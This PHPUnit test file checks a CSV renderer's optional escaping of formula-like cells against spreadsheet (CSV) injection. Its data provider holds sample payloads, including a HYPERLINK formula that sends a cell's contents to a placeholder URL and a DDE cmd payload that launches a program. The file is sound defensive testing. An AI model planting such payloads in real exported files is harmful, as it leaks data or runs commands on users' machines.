<?php

declare(strict_types=1);

namespace Paperdoc\Tests\Unit\Renderers;

use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;
use Paperdoc\Document\{Document, Heading, Section, Table};
use Paperdoc\Renderers\CsvRenderer;

/**
 * CSV injection (CWE-1236): a spreadsheet runs a cell that starts like a
 * formula. Escaping it changes the data, so it is done on request only.
 */
class CsvRendererFormulasTest extends TestCase
{
    /**
     * @return iterable<string, array{string}>
     */
    public static function formulas(): iterable
    {
        yield 'equals' => ['=HYPERLINK("https://example.org/?x="&A2,"Click")'];
        yield 'plus' => ["+SUM(1,1)*cmd|' /C calc'!A0"];
        yield 'minus' => ['-2+3'];
        yield 'at' => ['@SUM(1,1)'];
        yield 'tab' => ["\t=1+1"];
        yield 'carriage return' => ["\r=1+1"];
        yield 'line feed' => ["\n=1+1"];
    }

    #[DataProvider('formulas')]
    public function test_formula_is_escaped_on_request(string $formula): void
    {
        $this->assertSame([['safe', "'" . $formula]], $this->rows((new CsvRenderer())->setEscapeFormulas(), ['safe', $formula]));
    }

    #[DataProvider('formulas')]
    public function test_cells_are_written_as_they_are_by_default(string $formula): void
    {
        $this->assertSame([['safe', $formula]], $this->rows(new CsvRenderer(), ['safe', $formula]));
        $this->assertSame(
            [['safe', $formula]],
            $this->rows((new CsvRenderer())->setEscapeFormulas()->setEscapeFormulas(false), ['safe', $formula]),
        );
    }

    public function test_numbers_and_plain_texts_are_never_escaped(): void
    {
        $cells = ['-5', '+33123456789', '-0.25', '-1.5e-7', '', '0', 'a=b', "it's", '29,99'];

        $this->assertSame([$cells], $this->rows((new CsvRenderer())->setEscapeFormulas(), $cells));
    }

    public function test_text_outside_tables_is_escaped_too(): void
    {
        $section = Section::make('S');
        $section->addText('=1+1');
        $section->addElement(Heading::make('@SUM(1,1)'));

        $csv = (new CsvRenderer())->setBom(false)->setEscapeFormulas()
            ->render(Document::make('csv')->addSection($section));

        $this->assertSame("'=1+1\n\"'@SUM(1,1)\"\n", $csv);
    }

    /**
     * @param  list<string> $cells
     * @return list<list<string>>
     */
    private function rows(CsvRenderer $renderer, array $cells): array
    {
        $table = Table::make();
        $table->addRowFromArray($cells);

        $section = Section::make('S');
        $section->addElement($table);

        $handle = fopen('php://memory', 'r+');
        self::assertIsResource($handle);
        fwrite($handle, $renderer->setBom(false)->render(Document::make('csv')->addSection($section)));
        rewind($handle);

        $rows = [];

        while (($row = fgetcsv($handle, 0, ',', '"', '')) !== false) {
            $rows[] = array_map('strval', array_values($row));
        }

        fclose($handle);

        return $rows;
    }
}
